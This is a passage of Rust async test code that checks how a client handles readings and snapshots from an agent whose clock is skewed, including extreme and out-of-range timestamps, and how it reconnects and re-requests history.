      }
      agent.until_read().await;
      task.abort();
      assert_eq!(agent.script().orders, 0);
    }

    /// An agent whose clock is an hour or a year off has to work as any other.
    #[tokio::test]
    async fn it_takes_no_reading_from_before_zero_or_from_the_future() {
      const YEAR: i64 = 365 * 24 * 3_600_000;
      let started = Instant::now();
      for clock in [0, 3_600_000, -YEAR, YEAR] {
        let mut lab = Lab::start_with_clock(None, None, clock).await;
        let near = |at: i64| (at - mako_model::now()).abs() <= slack(started);
        let theirs = mako_model::now() + clock;
        while !matches!(lab.event().await, Event::Snapshot(snapshot) if near(snapshot.at())) {}
        let times = [i64::MIN, clock - 60_000, theirs - 60_000, theirs + 3_600_000, i64::MAX];
        lab.agent.whisper(&Response::History {
          readings: times.map(|at| Reading::default().with_at(at)).to_vec(),
        });
        let readings = loop {
          if let Event::History(readings) = lab.event().await {
            break readings;
          }
        };
        assert!(
          readings.len() == 1 && near(readings[0].at() + 60_000),
          "{clock}: {readings:?}"
        );
        for (count, at) in [theirs + 3_600_000, i64::MAX, i64::MIN].into_iter().enumerate() {
          lab.agent.whisper(&Response::Snapshot {
            snapshot: Box::new(mako_model::Snapshot::default().with_at(at)),
          });
          // It connects again, and asks for the history since the last good reading.
          let mut is_back = false;
          loop {
            match lab.event().await {
              Event::Connected(_) => is_back = true,
              Event::Snapshot(snapshot) => {
                assert!(near(snapshot.at()), "{clock}: {}", snapshot.at());
                if is_back {
                  break;
                }
              }
              _ => {}
            }
          }
          let histories = lab.agent.script().histories.clone();
          assert_eq!(histories.len(), count + 2);
          assert!(near(histories[count + 1].unwrap() - clock), "{clock}: {histories:?}");
        }
      }
    }

    #[tokio::test]
    async fn it_takes_times_that_no_clock_has() {
      for (clock, at) in [(i64::MIN / 2, i64::MAX), (i64::MAX / 2, i64::MIN)] {
        let mut lab = Lab::start_with_clock(None, None, clock).await;
        while !matches!(lab.event().await, Event::Snapshot(_)) {}
        lab.agent.whisper(&Response::History {
          readings: vec![Reading::default().with_at(at)],
        });
        lab.agent.whisper(&Response::Looked {
          at,
          newest: None,
        });
        let (mut history, mut looked) = (None, None);
        while looked.is_none() {
          match lab.event().await {
            Event::History(readings) => history = Some(readings.len()),
            Event::Looked(time) => looked = Some(time),
            Event::Snapshot(_) | Event::Newest(_) => {}
            other => panic!("{other:?}"),
          }
        }
        assert_eq!((history, looked), (Some(0), Some(at)));
      }
    }
  }
}
